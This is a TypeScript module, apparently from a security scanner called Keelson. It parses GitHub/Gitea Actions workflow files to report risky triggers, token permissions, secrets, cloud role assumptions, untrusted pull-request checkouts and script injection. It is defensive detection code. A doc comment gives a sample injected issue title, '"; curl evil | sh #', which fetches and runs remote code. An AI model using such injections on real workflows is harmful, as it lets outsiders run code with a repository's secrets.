// What a repository's GitHub Actions or Gitea Actions workflows do that matters
// for who can run code with the repository's secrets: which events start them,
// what each job's token may do, whether a job takes in a pull request's code and
// then runs something, which text an outsider writes goes straight into a
// script, which secrets a job names, where it runs and which cloud roles it signs
// in to. Read from the workflow files Keelson already fetches for the SBOM
// (src/core/sbom), and reduced at once: the files' text is never kept, only these
// facts (src/shared/workflows.ts), with the lines they're on.
//
// A reading of text, not of what a run did: findings from it are "likely". Where
// the reading can't tell (an expression picks the runner, a reusable workflow in
// another repository), it says so rather than guess safe.

import { WORKFLOW_FILE } from "./sbom/manifests.ts";
import { parseYaml, yentries, yget, yitems, yscalars, ytext, type YamlMap, type YamlNode, type YamlScalar } from "./yaml.ts";
import type { TokenLevel, UntrustedCode, WorkflowAssume, WorkflowFacts, WorkflowInjection, WorkflowJob, WorkflowPermissions } from "../shared/workflows.ts";

/**
 * Bump when what's read from a workflow changes, so every repository's workflows are read again (and only them: the SBOM
 * isn't remade). 2: zizmor's audit of the same files is kept beside the reading (src/core/zizmor.ts). 3: a file is read
 * past quoted text that closes at its key's own indent; the jobs below it used to be missed.
 */
export const WORKFLOW_FORMAT = 3;

/** Events whose runs have the repository's secrets and a token that may write, and that someone without write access can cause. */
export const OUTSIDE_EVENTS = ["pull_request_target", "issue_comment", "issues", "discussion", "discussion_comment", "workflow_run", "gollum"] as const;
/** Events whose runs from a fork have a read-only token and no secrets, and run the fork's own workflow. */
export const FORK_EVENTS = ["pull_request", "pull_request_review", "pull_request_review_comment"] as const;

/**
 * Contexts an outsider writes, and the events whose payload carries them. An expression from one of them inside a
 * script is run as shell or JavaScript: a title such as `"; curl evil | sh #` becomes a command. GitHub Security
 * Lab's list of untrusted input, limited to the events where someone without write access sets it.
 */
const UNTRUSTED_CONTEXTS: { re: RegExp; events: string[] }[] = [
  { re: /\bgithub\.event\.issue\.(title|body)\b/, events: ["issues", "issue_comment"] },
  { re: /\bgithub\.event\.comment\.body\b/, events: ["issue_comment", "discussion_comment"] },
  { re: /\bgithub\.event\.pull_request\.(title|body|head\.ref|head\.label|head\.repo\.default_branch)\b/, events: ["pull_request_target"] },
  { re: /\bgithub\.head_ref\b/, events: ["pull_request_target"] },
  { re: /\bgithub\.event\.discussion\.(title|body)\b/, events: ["discussion", "discussion_comment"] },
  { re: /\bgithub\.event\.pages\b[^}]*\bpage_name\b/, events: ["gollum"] },
  {
    re: /\bgithub\.event\.workflow_run\.(head_branch|display_title|head_commit\.(message|author\.(name|email)|committer\.(name|email))|pull_requests\b[^}]*\bhead\.ref)\b/,
    events: ["workflow_run"],
  },
  {
    re: /\btoJSON\(\s*github\.event(\.(issue|comment|pull_request|discussion))?\s*\)/,
    events: ["issues", "issue_comment", "pull_request_target", "discussion", "discussion_comment"],
  },
];

/** The events whose payload makes this expression an outsider's text; empty when it isn't one. */
export function untrustedEvents(expression: string): string[] {
  return [...new Set(UNTRUSTED_CONTEXTS.filter((c) => c.re.test(expression)).flatMap((c) => c.events))];
}

/** The part of an expression that names what an outsider writes ("github.event.issue.title"). */
function untrustedContext(expr: string): string | null {
  for (const c of UNTRUSTED_CONTEXTS) {
    const m = c.re.exec(expr);
    if (m) return m[0].replace(/\s+/g, "");
  }
  return null;
}

/** A checkout ref or a script's git command that takes the pull request's head or merge commit. */
const PR_REF =
  /\bgithub\.event\.pull_request\.(head\.(sha|ref)|merge_commit_sha)\b|\bgithub\.head_ref\b|\brefs\/pull\/|\bpull\/\$\{\{|\bgithub\.event\.workflow_run\.(head_sha|head_branch)\b/;
/** A ref taken from an earlier step's or job's output: how issue_comment and workflow_run workflows usually find a pull request's commit. */
const OUTPUT_REF = /\b(steps|needs)\.[\w-]+\.outputs\.[\w-]*(sha|ref|head|branch|commit|pr)[\w-]*/i;
/** The fork's repository. */
const FORK_REPO =
  /\bgithub\.event\.(pull_request\.head\.repo\.(full_name|clone_url|html_url|ssh_url)|workflow_run\.head_repository\.(full_name|clone_url|html_url))\b/;
/** Scripts that fetch a pull request's code. */
const FETCH =
  /\b(gh|hub)\s+pr\s+checkout\b|\bgit\s+fetch\b[^\n]*\bpull\/|\bgit\s+(fetch|checkout|switch|pull|merge|reset|worktree\s+add)\b[^\n]*(\$\{\{\s*(github\.event\.pull_request\.head\.(sha|ref|repo\.clone_url)|github\.head_ref|github\.event\.workflow_run\.head_(sha|branch))|\$\{?(GITHUB_HEAD_REF)\b)/;
/** Commands that only look at a fetched pull request, or move around: anything else after the fetch runs what it fetched. */
const INSPECTS = /^(git|echo|printf|cd|pushd|popd|ls|cat|export|set|true|gh\s+pr\s+(view|diff|comment|edit|review))\b/;

/** Whether a script that fetches a pull request's code goes on, in the same script, to run something. */
function runsAfterFetch(script: string): boolean {
  const m = FETCH.exec(script);
  if (!m) return false;
  const rest = script.slice((m.index ?? 0) + m[0].length);
  // The rest of the fetch command itself (its arguments), then each later command.
  const commands = rest.split(/&&|\|\||;|\n/).slice(1);
  return commands.map((c) => c.trim()).some((c) => c && !c.startsWith("#") && !INSPECTS.test(c));
}

/** Actions that run what they're given: a build of the checked-out Dockerfile, tests, or an install that runs packages' scripts. */
const EXECUTES = /^(docker\/build-push-action|docker\/bake-action|cypress-io\/github-action|pre-commit\/action|bahmutov\/npm-install|borales\/actions-yarn)@/i;

const INSIDERS: RegExp[] = [
  /head\.repo\.full_name\s*==\s*github\.repository\b/,
  /\bgithub\.repository\s*==\s*github\.event\.pull_request\.head\.repo\.full_name\b/,
  /head\.repo\.fork\s*==\s*false\b/,
  /!\s*github\.event\.pull_request\.head\.repo\.fork\b/,
  /author_association\s*==\s*['"](OWNER|MEMBER|COLLABORATOR)['"]/,
  /fromJSON\([^)]*\b(OWNER|MEMBER|COLLABORATOR)\b[^)]*\)\s*,\s*github\.event\.[\w.]*author_association/,
  /\bgithub\.(actor|triggering_actor)\s*==\s*['"]/,
  /\bgithub\.event\.(sender|comment\.user|issue\.user|pull_request\.user|review\.user)\.login\s*==\s*['"]/,
];
const LABEL = /contains\(\s*github\.event\.pull_request\.labels\.\*\.name|\bgithub\.event\.label\.name\s*==/;

/** `if:` alternatives: "a || b" is two ways in, and each must be closed for the condition to close it. */
const alternatives = (cond: string) => cond.replace(/^\s*\$\{\{|\}\}\s*$/g, "").split("||");

/** Whom a job's or step's `if:` lets in: only the repository's own people, only labelled pull requests, or anyone. */
export function gateOf(cond: string | null): "insiders" | "label" | null {
  if (!cond) return null;
  const alts = alternatives(cond);
  if (alts.every((a) => INSIDERS.some((re) => re.test(a)))) return "insiders";
  if (alts.every((a) => LABEL.test(a) || INSIDERS.some((re) => re.test(a)))) return "label";
  return null;
}

/** The events an `if:` limits a job or step to (github.event_name == 'push'), or null when it doesn't. */
function eventsOf(cond: string | null): { only: string[] | null; not: string[] } {
  if (!cond) return { only: null, not: [] };
  const not = [...cond.matchAll(/github\.event_name\s*!=\s*['"]([\w-]+)['"]/g)].map((m) => m[1]);
  const alts = alternatives(cond);
  const per = alts.map((a) => [...a.matchAll(/github\.event_name\s*==\s*['"]([\w-]+)['"]/g)].map((m) => m[1]));
  return { only: per.every((p) => p.length) ? [...new Set(per.flat())] : null, not };
}

/** Whether a condition can be true for any of these events. */
const allows = (e: { only: string[] | null; not: string[] }, events: readonly string[]) =>
  (!e.only || e.only.some((x) => events.includes(x))) && events.some((x) => !e.not.includes(x));

const BASE = [...OUTSIDE_EVENTS];

const level = (v: string | null): TokenLevel => (v === "write" ? "write" : v === "read" ? "read" : "none");

function permissionsOf(n: YamlNode | null, present: boolean): WorkflowPermissions {
  if (!present) return null;
  const t = ytext(n);
  if (t === "read-all") return { all: "read" };
  if (t === "write-all") return { all: "write" };
  if (n?.kind === "map") {
    if (!n.entries.length) return { all: "none" };
    return { scopes: Object.fromEntries(n.entries.map((e) => [e.key, level(ytext(e.value))])) };
  }
  // "permissions: {}" read as text, or an empty value.
  return { all: "none" };
}

const has = (n: YamlNode | null, key: string) => n?.kind === "map" && n.entries.some((e) => e.key === key);
const textsOf = (n: YamlNode | null): string[] =>
  n?.kind === "seq" ? yitems(n).flatMap((i) => (ytext(i) != null ? [ytext(i)!] : [])) : ytext(n) != null ? [ytext(n)!] : [];

/** Variables a workflow, job or step sets in `env:`. */
const envOf = (n: YamlNode | null): Map<string, string> => new Map(yentries(n).flatMap((e) => (ytext(e.value) != null ? [[e.key, ytext(e.value)!]] : [])));

/** `${{ env.X }}` replaced by X's value, where the workflow sets it: how a value an outsider writes reaches a ref or a script. */
function expand(text: string, env: Map<string, string>[]): string {
  let out = text;
  for (let k = 0; k < 3; k++) out = out.replace(/\$\{\{\s*env\.([A-Za-z_][A-Za-z0-9_]*)\s*\}\}/g, (all, v: string) => env.find((e) => e.has(v))?.get(v) ?? all);
  return out;
}

const SECRET = /\bsecrets\.([A-Za-z_][A-Za-z0-9_]*)\b|\bsecrets\[\s*['"]([^'"]+)['"]\s*\]/g;
function secretsIn(texts: string[]): string[] {
  const out = new Set<string>();
  for (const t of texts) {
    if (/toJSON\(\s*secrets\s*\)/.test(t)) out.add("*");
    for (const m of t.matchAll(SECRET)) {
      const name = m[1] ?? m[2];
      if (name.toUpperCase() !== "GITHUB_TOKEN") out.add(name);
    }
  }
  return [...out].sort();
}

const stepName = (step: YamlNode | null, k: number): string =>
  ytext(yget(step, "name")) ??
  ytext(yget(step, "id")) ??
  ytext(yget(step, "uses")) ??
  (ytext(yget(step, "run")) != null ? `run step ${k + 1}` : `step ${k + 1}`);

/** The line a match at `index` of a scalar's text is on. */
const lineAt = (s: YamlScalar, index: number) => s.textLine + (s.value.slice(0, index).match(/\n/g)?.length ?? 0);

/** Outsiders' text written into a script, directly or through a variable the workflow sets from it. */
function injectionsIn(s: YamlScalar | null, step: string, field: "run" | "script", env: Map<string, string>[]): WorkflowInjection[] {
  if (!s) return [];
  const out: WorkflowInjection[] = [];
  for (const m of s.value.matchAll(/\$\{\{([^}]*)\}\}/g)) {
    const expr = m[1].trim();
    let context = untrustedContext(expr);
    const v = /^env\.([A-Za-z_][A-Za-z0-9_]*)$/.exec(expr);
    if (!context && v) {
      const value = env.find((e) => e.has(v[1]))?.get(v[1]) ?? "";
      for (const inner of value.matchAll(/\$\{\{([^}]*)\}\}/g)) context ??= untrustedContext(inner[1]);
    }
    if (context) out.push({ line: lineAt(s, m.index ?? 0), step, expression: context, field });
  }
  return out;
}

function assumesIn(uses: string, w: YamlNode | null): WorkflowAssume[] {
  const literal = (key: string) => {
    const t = ytext(yget(w, key));
    return t && !t.includes("${{") ? t.trim() : null;
  };
  if (/^aws-actions\/configure-aws-credentials@/i.test(uses)) {
    const r = literal("role-to-assume");
    return r ? [{ cloud: "aws", id: r }] : [];
  }
  if (/^aliyun\/configure-aliyun-credentials-action@/i.test(uses)) {
    const r = literal("role-to-assume");
    return r ? [{ cloud: "alibaba", id: r }] : [];
  }
  if (/^google-github-actions\/auth@/i.test(uses)) {
    const r = literal("service_account");
    return r ? [{ cloud: "gcp", id: r.toLowerCase() }] : [];
  }
  return [];
}

function readJob(id: string, line: number, job: YamlNode | null, workflowEnv: Map<string, string>): WorkflowJob {
  const cond = ytext(yget(job, "if"));
  const runsOn = yget(job, "runs-on");
  let labels: string[] | null = null;
  let group: string | null = null;
  if (runsOn?.kind === "map") {
    group = ytext(yget(runsOn, "group"));
    labels = textsOf(yget(runsOn, "labels"));
  } else labels = textsOf(runsOn);
  if (labels.some((l) => l.includes("${{"))) labels = null;
  const env = yget(job, "environment");
  const secretsNode = yget(job, "secrets");
  const jobEnv = envOf(yget(job, "env"));
  const steps = yitems(yget(job, "steps"));
  const out: WorkflowJob = {
    id,
    line,
    name: ytext(yget(job, "name")),
    permissions: permissionsOf(yget(job, "permissions"), has(job, "permissions")),
    environment: env?.kind === "map" ? ytext(yget(env, "name")) : ytext(env),
    runsOn: labels,
    group,
    gate: gateOf(cond),
    calls: ytext(yget(job, "uses")),
    passesSecrets: ytext(secretsNode) === "inherit" ? "inherit" : secretsNode?.kind === "map" ? secretsNode.entries.map((e) => e.key) : null,
    secrets: secretsIn([...yscalars(job).map((s) => s.value), ...workflowEnv.values()]),
    untrusted: [],
    injections: [],
    assumes: [],
  };

  // Where the pull request's code comes in, and what runs after it.
  const takes: { k: number; item: Omit<UntrustedCode, "runs">; path: string | null; self?: boolean }[] = [];
  steps.forEach((step, k) => {
    const name = stepName(step, k);
    const stepEnv = envOf(yget(step, "env"));
    const scope = [stepEnv, jobEnv, workflowEnv];
    const stepIf = ytext(yget(step, "if"));
    // A step only the repository's own people, or only events nobody outside can cause, reach isn't a way in.
    if (gateOf(stepIf) === "insiders" || !allows(eventsOf(stepIf), [...BASE, ...FORK_EVENTS])) return;
    const outside = allows(eventsOf(stepIf), BASE);
    const uses = ytext(yget(step, "uses")) ?? "";
    const w = yget(step, "with");
    const run = yget(step, "run");
    const runText = ytext(run);
    out.assumes.push(...assumesIn(uses, w));

    if (/^actions\/checkout@/i.test(uses)) {
      const ref = expand(ytext(yget(w, "ref")) ?? "", scope);
      const repo = expand(ytext(yget(w, "repository")) ?? "", scope);
      const how = FORK_REPO.test(repo) ? "fork" : PR_REF.test(ref) || OUTPUT_REF.test(ref) ? "checkout" : null;
      if (how && outside)
        takes.push({
          k,
          item: { how, line: step?.line ?? line, step: name, checkout: { uses, unsafe: ytext(yget(w, "allow-unsafe-pr-checkout")) === "true" } },
          path: ytext(yget(w, "path")),
        });
    } else if (runText && outside && FETCH.test(expand(runText, scope))) {
      takes.push({ k, item: { how: "fetch", line: step?.line ?? line, step: name }, path: null, self: runsAfterFetch(expand(runText, scope)) });
    } else if (
      outside &&
      ((/^actions\/download-artifact@/i.test(uses) && /workflow_run\.id/.test(ytext(yget(w, "run-id")) ?? "")) ||
        /^dawidd6\/action-download-artifact@/i.test(uses) ||
        (/^actions\/github-script@/i.test(uses) && /downloadArtifact|listWorkflowRunArtifacts/.test(ytext(yget(w, "script")) ?? "")) ||
        (runText != null && /\bgh\s+run\s+download\b[^\n]*workflow_run\.id/.test(runText)))
    ) {
      takes.push({ k, item: { how: "artifact", line: step?.line ?? line, step: name }, path: ytext(yget(w, "path")) });
    }

    if (outside) {
      out.injections.push(...injectionsIn(run?.kind === "scalar" ? run : null, name, "run", scope));
      if (/^actions\/github-script@/i.test(uses)) {
        const script = yget(w, "script");
        out.injections.push(...injectionsIn(script?.kind === "scalar" ? script : null, name, "script", scope));
      }
    }
  });

  // What runs after: a script, an action from the checked-out code, or an action that runs what it's given. A
  // checkout into a folder of its own is only run by a step that goes into it.
  for (const t of takes) {
    const dir = t.path && t.path !== "." ? t.path.replace(/^\.\//, "").replace(/\/$/, "") : null;
    // A script that fetches the code and goes on to run something runs it itself.
    let runs: UntrustedCode["runs"] = t.self ? { line: t.item.line, step: t.item.step } : null;
    for (let k = t.k + 1; k < steps.length && !runs; k++) {
      const step = steps[k];
      const uses = ytext(yget(step, "uses")) ?? "";
      const runText = ytext(yget(step, "run"));
      const wd = ytext(yget(step, "working-directory")) ?? "";
      const local = uses.startsWith("./");
      const inDir = !dir || wd.replace(/^\.\//, "").startsWith(dir) || (runText ?? "").includes(dir) || uses.startsWith(`./${dir}`);
      if ((runText != null && inDir) || (local && inDir) || EXECUTES.test(uses)) runs = { line: step?.line ?? 0, step: stepName(step, k) };
    }
    out.untrusted.push({ ...t.item, runs });
  }
  return out;
}

/** One workflow file reduced to what the checks read. */
export function readWorkflow(path: string, text: string): WorkflowFacts {
  const unreadable: WorkflowFacts = { path, name: null, on: [], after: [], labelOnly: false, permissions: null, jobs: [], unreadable: true };
  let root: YamlNode | null;
  try {
    root = parseYaml(text);
  } catch {
    return unreadable;
  }
  if (root?.kind !== "map") return unreadable;
  // YAML 1.1 readers turn the key "on" into true; GitHub reads it as "on".
  const onNode = has(root, "on") ? yget(root, "on") : yget(root, "true");
  const on = onNode?.kind === "map" ? onNode.entries.map((e) => e.key) : textsOf(onNode);
  const prt = yget(onNode, "pull_request_target");
  const types = textsOf(yget(prt, "types"));
  const workflowEnv = envOf(yget(root, "env"));
  return {
    path,
    name: ytext(yget(root, "name")),
    on: [...new Set(on)],
    after: textsOf(yget(yget(onNode, "workflow_run"), "workflows")),
    labelOnly: types.length > 0 && types.every((t) => t === "labeled"),
    permissions: permissionsOf(yget(root, "permissions"), has(root, "permissions")),
    jobs: yentries(yget(root, "jobs")).map((e) => {
      const job = readJob(e.key, e.line, e.value, workflowEnv);
      const ev = eventsOf(ytext(yget(e.value as YamlMap, "if")));
      return { ...job, onlyOn: ev.only, notOn: ev.not };
    }),
  };
}

/** Every workflow among a repository's fetched files, read. */
export function readWorkflows(files: Map<string, string>): WorkflowFacts[] {
  return [...files]
    .filter(([path]) => WORKFLOW_FILE.test(path))
    .map(([path, text]) => readWorkflow(path, text))
    .sort((a, b) => a.path.localeCompare(b.path));
}
